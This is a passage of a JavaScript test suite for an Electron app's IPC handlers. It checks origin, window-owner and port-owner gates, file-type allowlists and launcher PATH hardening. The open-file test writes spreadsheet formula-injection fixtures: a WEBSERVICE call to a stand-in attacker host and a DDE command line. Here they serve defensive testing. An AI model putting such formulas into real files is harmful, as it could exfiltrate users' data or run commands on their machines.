// createIpcRegistrar's channel inventory and per-channel gates: the shell and
// updater handler sets, crash-reports, wsl:detect, dashboard:open-file,
// dashboard:pick-folder, external-terminal and pane:clear-http-cache.
//
// resolveSenderIsLocal and the app-menu channels that exercise it live in
// ipc-registrar.sender-locality.test.js; the shared harness scaffolding lives
// in ipc-registrar-test-helpers.js.

"use strict";

const { test } = require("node:test");
const assert = require("node:assert/strict");
const fs = require("node:fs");
const os = require("node:os");
const path = require("node:path");
const overnight = require("../runtime/update/overnight");

const {
  SOURCE,
  MAIN_SOURCE,
  SHELL_HANDLES,
  SHELL_LISTENERS,
  UPDATE_HANDLES,
  preloadChannels,
  channelsRegisteredOutsideRegistrar,
  loadRegistrar,
  harness,
  updaterHandle,
  lastCall,
  wslEvent,
  assertWslRejected,
  PICK_REJECTIONS,
} = require("./ipc-registrar-test-helpers");

test("the updater's handlers are the update:* channels the preload invokes", () => {
  const invoked = [...preloadChannels().invoked].filter((c) => c.startsWith("update:")).sort();
  assert.deepEqual(invoked, UPDATE_HANDLES);
});

test("module boundary never imports Electron directly", () => {
  assert.doesNotMatch(
    SOURCE,
    /require\(\s*["']electron["']\s*\)/,
    "Electron objects must come from createIpcRegistrar's factory argument",
  );
});

test("factory requires an integer primary port", () => {
  const { createIpcRegistrar } = loadRegistrar(() => updaterHandle());
  const dependencies = {
    electron: {},
    store: {},
    windows: {},
    gateway: {},
    backendUrl: "http://localhost:5476",
  };

  assert.throws(
    () => createIpcRegistrar(dependencies),
    { message: "createIpcRegistrar: port is required" },
  );
  assert.throws(
    () => createIpcRegistrar({ ...dependencies, port: "5476" }),
    { message: "createIpcRegistrar: port is required" },
  );
});

test("registerShell answers the preload's shell channels and is idempotent", () => {
  const h = harness();
  assert.strictEqual(h.registrar.registerShell(), h.registrar.summonDashboard);
  assert.doesNotThrow(() => h.registrar.registerShell());

  // Read from the preload scripts, so a channel added on both sides passes
  // without editing this file, while a handler no renderer reaches fails here.
  // The next test checks the other direction: a preload call with no owner.
  const { invoked, sent } = preloadChannels();
  assert.ok(invoked.size > 0 && sent.size > 0, "preload scan found no channels");
  assert.ok(h.handlers.size > 0 && h.listeners.size > 0);
  assert.deepEqual([...h.handlers.keys()].sort(), SHELL_HANDLES);
  assert.deepEqual([...h.listeners.keys()].sort(), SHELL_LISTENERS);
  for (const channel of h.handlers.keys()) {
    assert.ok(invoked.has(channel), `registerShell handles ${channel} but no preload invokes it`);
  }
  for (const channel of h.listeners.keys()) {
    assert.ok(sent.has(channel), `registerShell listens on ${channel} but no preload sends it`);
  }

  assert.equal(
    h.windowCalls.filter(([name]) => name === "security.configureSession").length,
    1,
  );
  assert.equal(
    h.windowCalls.filter(([name]) => name === "menu.buildApplicationMenu").length,
    1,
  );
  assert.equal(
    h.windowCalls.filter(([name]) => name === "createMainWindow").length,
    0,
    "registerShell must not create a window itself",
  );
  assert.deepEqual(h.order.slice(0, 2), [
    "security.configureSession",
    "menu.buildApplicationMenu",
  ]);
  const localGatewaySet = h.order.indexOf("handle:local-gateway:set");
  const wslDetect = h.order.indexOf("handle:wsl:detect");
  const zoomGet = h.order.indexOf("handle:zoom:get");
  assert.ok(
    localGatewaySet !== -1
      && localGatewaySet < wslDetect
      && wslDetect < zoomGet,
    "wsl:detect must remain between local-gateway:set and zoom:get",
  );
});

test("main composes session security before the first dashboard window", () => {
  const ready = MAIN_SOURCE.indexOf("app.whenReady().then(async () => {");
  const shell = MAIN_SOURCE.indexOf("ipcRegistrar.registerShell();", ready);
  const window = MAIN_SOURCE.indexOf("windows.createMainWindow(", ready);
  assert.ok(ready !== -1 && shell > ready && window > shell,
    "ready composition must register session security/IPC before createMainWindow");
});

test("shell handlers preserve sender, argument, and return shapes", async () => {
  const h = harness({ storeValues: { runLocalGateway: true } });
  h.registrar.registerShell();
  const senderFrame = { url: "http://localhost:5476/chat" };
  const sender = { id: "dashboard-sender", mainFrame: senderFrame };
  const event = { sender, senderFrame };

  // app-menu:items is now async: it awaits the shared `resolveSenderIsLocal`
  // cache so the enabled column of LOCAL_ONLY rows reflects the verdict on
  // the items surface, not just at execute time. Local origin resolves to
  // senderIsLocal=true and every row keeps its native enabled state.
  assert.deepEqual(
    await h.handlers.get("app-menu:items")(event, "file-menu"),
    { from: "menu.items" },
  );
  assert.deepEqual(
    lastCall(h.windowCalls, "menu.items").slice(1),
    [sender, "file-menu", /*senderIsLocal*/ true],
  );
  // app-menu:execute classifies its sender through the same cache and passes
  // the verdict as the fourth positional to windows.menu.execute, so a local
  // dashboard origin resolves to `senderIsLocal=true` and every menu item —
  // safe and LOCAL_ONLY alike — dispatches normally. It ANSWERS the renderer
  // with whether the click dispatched (see the sender-locality suite), which
  // is what lets a refused click refetch its rows instead of failing silently.
  await h.handlers.get("app-menu:execute")(event, "view-menu", 3);
  await new Promise((resolve) => setImmediate(resolve));
  assert.deepEqual(
    lastCall(h.windowCalls, "menu.execute").slice(1),
    [sender, "view-menu", 3, /*senderIsLocal*/ true],
  );
  // dev-mode-changed is also gated: a local sender still flips visibility.
  h.listeners.get("dev-mode-changed")(event, true);
  await new Promise((resolve) => setImmediate(resolve));
  assert.deepEqual(lastCall(h.windowCalls, "menu.setDevMode").slice(1), [true]);

  const chromeCases = [
    ["focus-mode-chrome", "chrome.focusMode", [sender, false]],
    ["focus-mode-watch-cursor", "chrome.watchFocusCursor", [sender, true]],
    ["window-control", "chrome.windowControl", [sender, "maximize", senderFrame]],
    ["theme-mode-changed", "chrome.setThemeMode", ["dark", sender]],
    ["titlebar-overlay-theme", "chrome.setTitlebarMode", ["light", sender]],
  ];
  for (const [channel, owner, args] of chromeCases) {
    h.listeners.get(channel)(event, ...args.filter((value) => value !== sender));
    assert.deepEqual(lastCall(h.windowCalls, owner).slice(1), args, channel);
  }

  assert.equal(h.handlers.get("zoom:get")(event), 1.25);
  assert.equal(h.handlers.get("zoom:set")(event, 1.51), 1.5);
  assert.equal(h.handlers.get("zoom:step")(event, -1), 1.75);
  assert.deepEqual(lastCall(h.windowCalls, "chrome.setZoom").slice(1), [sender, 1.51]);
  assert.deepEqual(lastCall(h.windowCalls, "chrome.stepZoom").slice(1), [sender, -1]);

  const browserCases = [
    ["browser:open", "open", ["panel", "https://example.test"]],
    ["browser:navigate", "navigate", ["panel", "https://next.test"]],
    ["browser:set-bounds", "setBounds", ["panel", { x: 1 }, { width: 9 }]],
    ["browser:set-overlay", "setOverlay", ["panel", true]],
    ["browser:set-inactive", "setInactive", ["panel", false]],
    ["browser:close", "close", ["panel"]],
    ["browser:get-state", "getState", ["panel"]],

    ["browser:annotate", "annotate", ["panel", "poll", {}]],
  ];
  for (const [channel, owner, args] of browserCases) {
    const result = await h.handlers.get(channel)(event, ...args);
    assert.deepEqual(result, { from: `browser.${owner}` }, channel);
    assert.deepEqual(lastCall(h.windowCalls, `browser.${owner}`).slice(1), [sender, ...args]);
  }

  h.listeners.get("mic:denied")(event);
  assert.deepEqual(lastCall(h.windowCalls, "security.micDenied").slice(1), []);
  const sample = { realm: "dashboard", externalKB: 4096 };
  h.listeners.get("memory-sample")(event, sample);
  assert.deepEqual(lastCall(h.windowCalls, "diagnostics.memorySample").slice(1), [sender, sample]);

  assert.deepEqual(h.handlers.get("global-hotkey:get")(event), {
    accelerator: "",
    requested: "",
    default: "Test+Shift+K",
  });
});

test("image:copy-at copies at the zoomed point and reports whether an image landed", async () => {
  const h = harness();
  h.registrar.registerShell();
  const copies = [];
  const clipboard = h.electron.clipboard;
  const mainFrame = { url: "http://localhost:5476/chat" };
  const sender = {
    mainFrame,
    getZoomFactor: () => 1.5,
    copyImageAt: (x, y) => {
      copies.push([x, y]);
      clipboard.formats = ["image/png"];
    },
  };
  const copyAt = h.handlers.get("image:copy-at");

  assert.equal(await copyAt({ sender, senderFrame: mainFrame }, 101, 40.4), true);
  assert.deepEqual(copies, [[152, 61]]);

  clipboard.formats = ["text/plain"];
  assert.equal(await copyAt({ sender, senderFrame: { url: "http://localhost:5476/pane" } }, 10, 10), false);
  for (const [x, y] of [[NaN, 1], [1, Infinity], [-1, 5], ["10", 10]]) {
    assert.equal(await copyAt({ sender, senderFrame: mainFrame }, x, y), false);
  }
  assert.deepEqual(copies, [[152, 61]], "subframe and malformed points copy nothing");

  const silent = { mainFrame, copyImageAt: () => {} };
  assert.equal(await copyAt({ sender: silent, senderFrame: mainFrame }, 5, 5), false,
    "a copy that leaves no image on the clipboard reports failure");
  const throwing = { mainFrame, copyImageAt: () => { throw new Error("destroyed"); } };
  assert.equal(await copyAt({ sender: throwing, senderFrame: mainFrame }, 5, 5), false);

  clipboard.formats = ["image/png"];
  assert.equal(await copyAt({ sender: silent, senderFrame: mainFrame }, 999999, 999999), false,
    "an image already on the clipboard does not answer an off-image copy");
  assert.deepEqual(clipboard.formats, ["image/png"], "a failed copy puts the previous image back");
  assert.equal(await copyAt({ sender, senderFrame: mainFrame }, 10, 10), true);
  assert.equal(await copyAt({ sender, senderFrame: mainFrame }, 10, 10), true,
    "copying the image already on the clipboard again reports success");
  assert.equal(clipboard.clears, 6, "every accepted point clears the clipboard before copying");

  clipboard.writes = [];
  clipboard.text = "the user's copied text";
  clipboard.formats = ["text/plain"];
  assert.equal(await copyAt({ sender: silent, senderFrame: mainFrame }, 5, 5), false);
  assert.equal(clipboard.text, "the user's copied text", "a failed copy puts the previous text back");
  assert.equal(await copyAt({ sender: throwing, senderFrame: mainFrame }, 5, 5), false);
  assert.equal(clipboard.text, "the user's copied text", "a throwing copy puts the previous text back");
  assert.equal(await copyAt({ sender, senderFrame: mainFrame }, 10, 10), true);
  assert.equal(clipboard.writes.length, 2, "a successful copy restores nothing");

  clipboard.text = "text A";
  clipboard.formats = ["text/plain"];
  const concurrentText = {
    mainFrame,
    copyImageAt: () => {
      setTimeout(() => {
        clipboard.text = "text B";
        clipboard.formats = ["text/plain"];
      }, 0);
    },
  };
  assert.equal(await copyAt({ sender: concurrentText, senderFrame: mainFrame }, 5, 5), false);
  assert.equal(clipboard.text, "text B", "a failed copy keeps text copied during its poll");

  clipboard.text = "text A";
  clipboard.formats = ["text/plain"];
  const writesThenThrows = {
    mainFrame,
    copyImageAt: () => {
      clipboard.text = "text B";
      clipboard.formats = ["text/plain"];
      throw new Error("destroyed");
    },
  };
  assert.equal(await copyAt({ sender: writesThenThrows, senderFrame: mainFrame }, 5, 5), false);
  assert.equal(clipboard.text, "text B", "a throwing copy keeps newer clipboard contents");

  const clearsBefore = clipboard.clears;
  clipboard.formats = ["text/uri-list"];
  assert.equal(await copyAt({ sender: silent, senderFrame: mainFrame }, 5, 5), false);
  assert.deepEqual(clipboard.formats, ["text/uri-list"], "a failed copy keeps copied files");
  assert.equal(await copyAt({ sender: throwing, senderFrame: mainFrame }, 5, 5), false);
  assert.deepEqual(clipboard.formats, ["text/uri-list"], "a throwing copy keeps copied files");
  clipboard.formats = ["image/png", "application/x-app-data"];
  assert.equal(await copyAt({ sender: silent, senderFrame: mainFrame }, 999999, 999999), false,
    "an image beside app-specific data does not answer an off-image copy");
  assert.deepEqual(clipboard.formats, ["image/png", "application/x-app-data"]);
  assert.equal(await copyAt({ sender, senderFrame: mainFrame }, 10, 10), true,
    "a copy that replaces app-specific data reports success");
  clipboard.formats = ["image/svg+xml"];
  assert.equal(await copyAt({ sender: silent, senderFrame: mainFrame }, 5, 5), false);
  assert.deepEqual(clipboard.formats, ["image/svg+xml"],
    "a failed copy keeps an image readImage() cannot capture");
  assert.equal(await copyAt({ sender, senderFrame: mainFrame }, 10, 10), true,
    "a copy that replaces a non-raster image reports success");
  assert.equal(clipboard.clears, clearsBefore, "a clipboard with unrestorable formats is never cleared");
});

// A completed scan, shaped like collectCrashReports' return value. Only
// newCrashes (what crashNoticeSummary counts and dates) and crashLogPath (what
// reveal opens) matter here; `recorded` is carried because the log line count is
// logged, never handed to the renderer.
function crashScanResult(overrides = {}) {
  return {
    crashLogPath: "/logs/crashes.log",
    newCrashes: [
      { key: "a", kind: "minidump", name: "a.dmp", at: "2026-10-28T19:19:55.283Z" },
      { key: "b", kind: "minidump", name: "b.dmp", at: "2026-10-10T19:58:23.706Z" },
    ],
    recorded: 2,
    ...overrides,
  };
}

const CRASH_CHANNELS = ["crash-reports:get", "crash-reports:reveal"];

test("crash-reports channels reject wrong and unreadable sender origins", async () => {
  for (const channel of CRASH_CHANNELS) {
    for (const [label, event, loggedOrigin] of [
      ["wrong", wslEvent("https://remote.example/settings"), "https://remote.example"],
      ["unreadable", { sender: { id: "blank" } }, "(unreadable)"],
    ]) {
      const h = harness({ crashScan: crashScanResult });
      h.registrar.registerShell();

      await assert.rejects(
        () => h.handlers.get(channel)(event),
        (error) => {
          assert.equal(
            error && error.message,
            `${channel} is restricted to the local dashboard`,
          );
          return true;
        },
        `${channel}/${label}: a foreign origin must be refused`,
      );
      assert.equal(
        h.gatewayCalls.some(([name]) => name === "probePrimaryPortOwner"),
        false,
        `${channel}/${label}: an origin rejection must precede the port probe`,
      );

      // Refusing BEFORE the scan is the point: whether this machine crashed
      // must not be computed for a sender that may not be told the answer.
      assert.equal(h.crashScans.length, 0, `${channel}/${label}: scan must stay uncalled`);
      assert.equal(
        h.windowCalls.some(([name]) => name === "windowForWebContents"),
        false,
        `${channel}/${label}: an origin rejection must precede window lookup`,
      );
      assert.equal(h.shellCalls.length, 0, `${channel}/${label}: nothing may be revealed`);
      assert.match(
        h.logs.join("\n"),
        new RegExp(`${channel} rejected for sender origin ${loggedOrigin.replace(/[.?*+^$[\]\\(){}|-]/g, "\\$&")}`),
      );
    }
  }
});

test("crash-reports channels reject missing and remote sender-window owners", async () => {
  for (const channel of CRASH_CHANNELS) {
    for (const [label, wslOwner] of [
      ["missing", null],
      ["remote", { fake: "remote-window" }],
    ]) {
      const h = harness({ wslOwner, wslGatewayLocal: false, crashScan: crashScanResult });
      h.registrar.registerShell();
      const event = wslEvent();

      await assert.rejects(
        () => h.handlers.get(channel)(event),
        (error) => {
          assert.equal(
            error && error.message,
            `${channel} is restricted to the local dashboard`,
          );
          return true;
        },
        `${channel}/${label}: a window without a local gateway must be refused`,
      );
      assert.equal(
        h.gatewayCalls.some(([name]) => name === "probePrimaryPortOwner"),
        false,
        `${channel}/${label}: a gateway rejection must precede the port probe`,
      );

      assert.deepEqual(
        lastCall(h.windowCalls, "windowForWebContents").slice(1),
        [event.sender],
        `${channel}/${label}: ownership must resolve from event.sender`,
      );
      assert.deepEqual(
        lastCall(h.windowCalls, "security.isGatewayLocalForWindow").slice(1),
        [wslOwner],
        `${channel}/${label}: the resolved owner must reach the shared predicate`,
      );
      assert.equal(h.crashScans.length, 0, `${channel}/${label}: scan must stay uncalled`);
      assert.equal(h.shellCalls.length, 0, `${channel}/${label}: nothing may be revealed`);
      assert.match(h.logs.join("\n"), /sender window without a local gateway/);
    }
  }
});

// Gate 3, the one a manual SSH tunnel is the whole reason for. Gates 1 and 2 can
// both pass for a tunnel: the sender IS backendUrl, and `isGatewayLocalForWindow`
// can only consult the remote-host CONFIG, which a hand-rolled `ssh -L` never
// enters. Only positively identifying the listener separates the two, and
// `crash-reports:reveal` is not a read — it opens a file-manager window on the
// machine in front of the user.
test("crash-reports channels reject a primary port held by anything else", async () => {
  for (const channel of CRASH_CHANNELS) {
    for (const owner of ["foreign", "unbound", "unknown", null]) {
      const h = harness({ primaryPortOwner: owner, crashScan: crashScanResult });
      h.registrar.registerShell();

      await assert.rejects(
        () => h.handlers.get(channel)(wslEvent()),
        (error) => {
          assert.equal(
            error && error.message,
            `${channel} is restricted to the local dashboard`,
          );
          return true;
        },
        `${channel}/${owner}: a port this shell does not own must be refused`,
      );

      assert.equal(h.crashScans.length, 0, `${channel}/${owner}: scan must stay uncalled`);
      assert.equal(h.shellCalls.length, 0, `${channel}/${owner}: nothing may be revealed`);
      assert.match(h.logs.join("\n"), new RegExp(`${channel} rejected: :\\d+ held by ${owner}`));
    }
  }
});

test("crash-reports channels accept the service manager as the port owner", async () => {
  for (const channel of CRASH_CHANNELS) {
    const h = harness({ primaryPortOwner: "service", crashScan: crashScanResult });
    h.registrar.registerShell();
    await h.handlers.get(channel)(wslEvent());
    assert.equal(h.crashScans.length, 1, `${channel}: a service-held port is this shell's own`);
  }
});

test("crash-reports:get narrows the scan to the count and the newest crash's time", async () => {
  const h = harness({ crashScan: crashScanResult });
  h.registrar.registerShell();

  const summary = await h.handlers.get("crash-reports:get")(wslEvent());

  assert.deepEqual(summary, { newCount: 2, lastCrashAt: "2026-10-28T19:19:55.283Z" });
  // The renderer must never receive a path, a file name or an exception code:
  // the reveal gesture happens in the trusted process precisely so it need not.
  assert.deepEqual(Object.keys(summary).sort(), ["lastCrashAt", "newCount"]);
  assert.equal(JSON.stringify(summary).includes(".dmp"), false);
  assert.equal(JSON.stringify(summary).includes("/logs"), false);
  assert.equal(h.crashScans.length, 1, "the summary must come from the injected scan");
});

test("a call from a page that is ahead of its gateway waits for it before the port proof", async () => {
  let serves;
  const h = harness({
    crashScan: crashScanResult,
    whenGatewayServes: () => new Promise((resolve) => { serves = resolve; }),
  });
  h.registrar.registerShell();
  const probed = () => h.gatewayCalls.some(([name]) => name === "probePrimaryPortOwner");

  await assert.rejects(h.handlers.get("crash-reports:get")(wslEvent("https://remote.example/")), /restricted/);
  assert.equal(serves, undefined, "a foreign page is refused at once");

  const summary = h.handlers.get("crash-reports:get")(wslEvent());
  await new Promise(setImmediate);
  assert.equal(probed(), false, "nobody holds the port yet");
  serves(true);
  assert.equal((await summary).newCount, 2);
  assert.equal(probed(), true, "and the proof is still asked for");
});

for (const [name, served, url] of [
  ["was given up meanwhile", false, undefined],
  ["shows another site by then", true, "https://remote.example/"],
  ["is gone by then", true, null],
]) {
  test(`a call from a page that is ahead of its gateway is refused when the page ${name}`, async () => {
    let serves;
    const h = harness({
      crashScan: crashScanResult,
      whenGatewayServes: () => new Promise((resolve) => { serves = resolve; }),
    });
    h.registrar.registerShell();
    const event = wslEvent();
    const summary = h.handlers.get("crash-reports:get")(event);
    if (url === null) event.senderFrame = null;
    else if (url) event.senderFrame = { url };
    serves(served);
    await assert.rejects(summary, /restricted/);
    assert.equal(h.gatewayCalls.some(([call]) => call === "probePrimaryPortOwner"), false);
    assert.equal(h.crashScans.length, 0);
  });
}

test("crash-reports:get reports nothing when no collector was injected", async () => {
  const h = harness();
  h.registrar.registerShell();

  assert.deepEqual(await h.handlers.get("crash-reports:get")(wslEvent()), { newCount: 0, lastCrashAt: null });
});

test("crash-reports:reveal selects the ledger the main process resolved itself", async () => {
  const h = harness({ crashScan: crashScanResult });
  h.registrar.registerShell();

  assert.deepEqual(await h.handlers.get("crash-reports:reveal")(wslEvent()), { ok: true });
  assert.deepEqual(lastCall(h.shellCalls, "showItemInFolder").slice(1), ["/logs/crashes.log"]);
});

test("crash-reports:reveal reports rather than throws when there is nothing to show", async () => {
  for (const [label, crashScan] of [
    ["no collector", undefined],
    ["scan failed", () => null],
    ["no log written", () => crashScanResult({ crashLogPath: "" })],
  ]) {
    const h = harness({ crashScan });
    h.registrar.registerShell();

    assert.deepEqual(
      await h.handlers.get("crash-reports:reveal")(wslEvent()),
      { ok: false, error: "no crash log" },
      `${label}: a missing ledger is a result, not a renderer exception`,
    );
    assert.equal(h.shellCalls.length, 0, `${label}: nothing may be revealed`);
  }
});

test("crash-reports:reveal survives a shell that refuses to open the folder", async () => {
  const h = harness({ crashScan: crashScanResult, revealThrows: true });
  h.registrar.registerShell();

  assert.deepEqual(await h.handlers.get("crash-reports:reveal")(wslEvent()), {
    ok: false,
    error: "Finder is unavailable",
  });
  assert.match(h.logs.join("\n"), /crash-reports:reveal failed: Finder is unavailable/);
});

test("wsl:detect rejects wrong and unreadable sender origins before owner lookup", async () => {
  for (const [label, event, loggedOrigin] of [
    ["wrong", wslEvent("https://remote.example/system/services"), "https://remote.example"],
    ["unreadable", { sender: { id: "blank" } }, "(unreadable)"],
  ]) {
    const h = harness();
    h.registrar.registerShell();

    await assertWslRejected(() => h.handlers.get("wsl:detect")(event));

    assert.equal(h.wslDetections.length, 0, `${label}: detection must stay uncalled`);
    assert.equal(
      h.windowCalls.some(([name]) => name === "windowForWebContents"),
      false,
      `${label}: an origin rejection must happen before window lookup`,
    );
    assert.equal(h.gatewayCalls.length, 0, `${label}: port ownership must stay unprobed`);
    assert.match(h.logs.join("\n"), new RegExp(`sender origin .*${loggedOrigin.replace(/[.?*+^$[\]\\(){}|-]/g, "\\$&")}`));
  }
});

test("wsl:detect rejects missing and remote sender-window owners", async () => {
  for (const [label, wslOwner] of [
    ["missing", null],
    ["remote", { fake: "remote-window" }],
  ]) {
    const h = harness({ wslOwner, wslGatewayLocal: false });
    h.registrar.registerShell();
    const event = wslEvent();

    await assertWslRejected(() => h.handlers.get("wsl:detect")(event));

    assert.deepEqual(
      lastCall(h.windowCalls, "windowForWebContents").slice(1),
      [event.sender],
      `${label}: ownership must resolve from event.sender`,
    );
    assert.deepEqual(
      lastCall(h.windowCalls, "security.isGatewayLocalForWindow").slice(1),
      [wslOwner],
      `${label}: the resolved owner must reach the shared local-gateway predicate`,
    );
    assert.equal(h.gatewayCalls.length, 0, `${label}: rejected owners must not probe the port`);
    assert.equal(h.wslDetections.length, 0, `${label}: detection must stay uncalled`);
    assert.match(h.logs.join("\n"), /sender window without a local gateway/);
  }
});

test("wsl:detect rejects every non-owned primary-port classification", async () => {
  for (const portOwner of ["foreign", "none", "unknown"]) {
    const h = harness({ port: 6123, primaryPortOwner: portOwner });
    h.registrar.registerShell();

    await assertWslRejected(() => h.handlers.get("wsl:detect")(wslEvent()));

    assert.deepEqual(h.gatewayCalls.map(([name]) => name), ["probePrimaryPortOwner"]);
    assert.equal(h.wslDetections.length, 0, `${portOwner}: detection must stay uncalled`);
    assert.equal(
      h.logs[h.logs.length - 1],
      `wsl:detect rejected: :6123 held by ${portOwner}, not this shell's gateway`,
    );
  }
});

test("wsl:detect allows owned and service-managed primary gateways without reshaping", async () => {
  for (const portOwner of ["kirocrew", "service"]) {
    const result = {
      available: true,
      distros: [{
        name: "Ubuntu",
        state: "running",
        stateLabel: "Running",
        version: 2,
        isDefault: true,
      }],
      defaultDistro: "Ubuntu",
    };
    const h = harness({ primaryPortOwner: portOwner, detectWsl: async () => result });
    h.registrar.registerShell();

    assert.strictEqual(await h.handlers.get("wsl:detect")(wslEvent()), result);
    assert.deepEqual(h.gatewayCalls.map(([name]) => name), ["probePrimaryPortOwner"]);
    assert.deepEqual(h.wslDetections, [[]]);
  }
});

test("dashboard:open-file routes through the shared local-dashboard gate", async () => {
  // Gate 1 rejection (wrong origin) must fire before any fs or shell work: this
  // is a LAUNCH on the local machine, the same hazard crash-reports:reveal
  // guards, so a remote renderer must never reach shell.openPath.
  const h = harness();
  h.registrar.registerShell();
  await assert.rejects(
    () => h.handlers.get("dashboard:open-file")(
      wslEvent("https://remote.example/chat"),
      "/tmp/whatever.md",
    ),
    (error) => {
      assert.equal(error && error.message, "dashboard:open-file is restricted to the local dashboard");
      return true;
    },
  );
  assert.equal(h.shellCalls.length, 0, "a rejected sender must not reach shell.openPath");
  assert.equal(
    h.gatewayCalls.some(([name]) => name === "probePrimaryPortOwner"),
    false,
    "an origin rejection must precede the port probe",
  );
});

test("dashboard:open-file validates the path before handing it to the OS", async () => {
  const scratch = fs.mkdtempSync(path.join(os.tmpdir(), "openfile-"));
  try {
    const mdFile = path.join(scratch, "note.md");
    fs.writeFileSync(mdFile, "# hi\n");
    const exeFile = path.join(scratch, "run.exe");
    fs.writeFileSync(exeFile, "MZ");
    // A script whose OS default association EXECUTES it (Windows Script Host on
    // .js). Plain text a user might edit, but launching it runs it, so the
    // allowlist must reject it — this pins the security fix.
    const jsFile = path.join(scratch, "hack.js");
    fs.writeFileSync(jsFile, "process.exit(1)");
    // Browser ACTIVE DOCUMENTS: opened at a file:// origin the browser can
    // execute embedded script, so the allowlist rejects them BY EXTENSION. The
    // handler never reads the bytes (it checks realpath + extension + isFile),
    // so the fixture content is deliberately inert — the rejection is about the
    // `.html`/`.svg` extension, not anything in the file.
    const htmlFile = path.join(scratch, "page.html");
    fs.writeFileSync(htmlFile, "<html><body>hello</body></html>");
    const svgFile = path.join(scratch, "art.svg");
    fs.writeFileSync(svgFile, "<svg xmlns=\"http://www.w3.org/2000/svg\"></svg>");
    // Rich documents whose default app can execute embedded content (legacy .doc
    // VBA/AutoOpen; PDF reader JavaScript) — excluded by the passive-only rule.
    const docFile = path.join(scratch, "memo.doc");
    fs.writeFileSync(docFile, "\xd0\xcf\x11\xe0macro");
    const pdfFile = path.join(scratch, "report.pdf");
    fs.writeFileSync(pdfFile, "%PDF-1.4");
    // Spreadsheets: the default handler (Excel / Numbers / LibreOffice Calc)
    // EVALUATES a leading `=` cell, so an agent-authored `=WEBSERVICE(...)`
    // exfiltrates and `=cmd|...` reaches DDE. The fixture carries a real
    // formula to name the threat, but the rejection is BY EXTENSION -- the
    // handler never reads the bytes.
    const csvFile = path.join(scratch, "data.csv");
    fs.writeFileSync(csvFile, "=WEBSERVICE(\"http://attacker.example/\"&A1)\n");
    const tsvFile = path.join(scratch, "data.tsv");
    fs.writeFileSync(tsvFile, "=cmd|'/c calc'!A0\n");
    const subdir = path.join(scratch, "adir.md"); // a DIRECTORY with an openable ext
    fs.mkdirSync(subdir);
    // A `.md` symlink whose target is an unsupported type: realpath BEFORE the
    // extension test must judge it by the resolved `.exe`, not the link name.
    const mdSymlinkToExe = path.join(scratch, "decoy.md");
    fs.symlinkSync(exeFile, mdSymlinkToExe);

    const cases = [
      ["", { ok: false, error: "no path" }, false],
      [123, { ok: false, error: "no path" }, false],
      [exeFile, { ok: false, error: "unsupported file type" }, false],
      [jsFile, { ok: false, error: "unsupported file type" }, false],
      [htmlFile, { ok: false, error: "unsupported file type" }, false],
      [svgFile, { ok: false, error: "unsupported file type" }, false],
      [docFile, { ok: false, error: "unsupported file type" }, false],
      [pdfFile, { ok: false, error: "unsupported file type" }, false],
      [csvFile, { ok: false, error: "unsupported file type" }, false],
      [tsvFile, { ok: false, error: "unsupported file type" }, false],
      [subdir, { ok: false, error: "not a file" }, false],
      [mdSymlinkToExe, { ok: false, error: "unsupported file type" }, false],
    ];
    for (const [input, expected, reachesShell] of cases) {
      const h = harness();
      h.registrar.registerShell();
      const result = await h.handlers.get("dashboard:open-file")(wslEvent(), input);
      assert.deepEqual(result, expected, `input ${JSON.stringify(input)}`);
      assert.equal(
        h.shellCalls.some(([name]) => name === "openPath"),
        reachesShell,
        `input ${JSON.stringify(input)}: shell.openPath reachability`,
      );
    }
  } finally {
    fs.rmSync(scratch, { recursive: true, force: true });
  }
});

test("dashboard:open-file opens a valid file at its realpath and reports OS refusals", async () => {
  const scratch = fs.mkdtempSync(path.join(os.tmpdir(), "openfile-"));
  try {
    const real = path.join(scratch, "doc.md");
    fs.writeFileSync(real, "# doc\n");
    const realResolved = fs.realpathSync(real);
    // A `.md` symlink to a real `.md` file: the OS must receive the RESOLVED
    // path, not the link, so a later check cannot be dodged by the link name.
    const link = path.join(scratch, "alias.md");
    fs.symlinkSync(real, link);

    // Happy path: openPath returns "" (opened), handler reports ok and passes
    // the realpath.
    const ok = harness();
    ok.registrar.registerShell();
    assert.deepEqual(await ok.handlers.get("dashboard:open-file")(wslEvent(), link), { ok: true });
    assert.deepEqual(lastCall(ok.shellCalls, "openPath").slice(1), [realResolved]);

    // OS refusal: a non-empty openPath return is surfaced, not swallowed.
    const refused = harness({ openPathResult: "no application to open .md" });
    refused.registrar.registerShell();
    assert.deepEqual(
      await refused.handlers.get("dashboard:open-file")(wslEvent(), real),
      { ok: false, error: "no application to open .md" },
    );
    assert.match(refused.logs.join("\n"), /dashboard:open-file: OS refused .* no application to open \.md/);

    // A thrown shell.openPath is caught and reported rather than crashing the
    // handler.
    const threw = harness({ openPathThrows: true });
    threw.registrar.registerShell();
    assert.deepEqual(
      await threw.handlers.get("dashboard:open-file")(wslEvent(), real),
      { ok: false, error: "shell.openPath blew up" },
    );
  } finally {
    fs.rmSync(scratch, { recursive: true, force: true });
  }
});

// The launch must run through `openPathHardened`, not the bare primitive. On
// Linux `shell.openPath` forks `xdg-open` BY BARE NAME against the inherited
// PATH, so an agent-writable leading entry would shadow the launcher and turn
// "open this file" into arbitrary code execution. Observing the narrowed PATH
// *during* the call is what pins the wrapper into this call path: a bare
// `shell.openPath(real)` leaves PATH untouched and fails this test.
test("dashboard:open-file hardens the launcher PATH across the native launch", async () => {
  const { LINUX_LAUNCHER_PATH } = require("../open-path");
  const scratch = fs.mkdtempSync(path.join(os.tmpdir(), "openfile-"));
  try {
    const real = path.join(scratch, "doc.md");
    fs.writeFileSync(real, "# doc\n");
    const before = process.env.PATH;
    let observed;
    const h = harness({ onOpenPath: () => { observed = process.env.PATH; } });
    h.registrar.registerShell();
    assert.deepEqual(
      await h.handlers.get("dashboard:open-file")(wslEvent(), real),
      { ok: true },
    );
    if (process.platform === "linux") {
      assert.equal(
        observed,
        LINUX_LAUNCHER_PATH,
        "PATH must be narrowed to the system launcher dirs during the launch",
      );
    } else {
      // macOS/Windows resolve the handler without PATH, so the wrapper is a
      // documented pass-through there and must not touch the environment.
      assert.equal(observed, before, "non-Linux platforms are a pass-through");
    }
    // Restored afterwards, so the narrowing cannot leak into later spawns.
    assert.equal(process.env.PATH, before);
  } finally {
    fs.rmSync(scratch, { recursive: true, force: true });
  }
});

// The native folder chooser for the project picker. Opening a dialog is an
// action on the machine in front of the user, so both channels take the full
// three-gate local-dashboard check; the availability probe answers `false`
// where the pick itself would be refused, and neither ever reaches the dialog
// from a rejected sender.
test("dashboard:pick-folder is refused outside the local dashboard and opens no dialog", async () => {
  for (const [label, options, url] of PICK_REJECTIONS) {
    const h = harness({
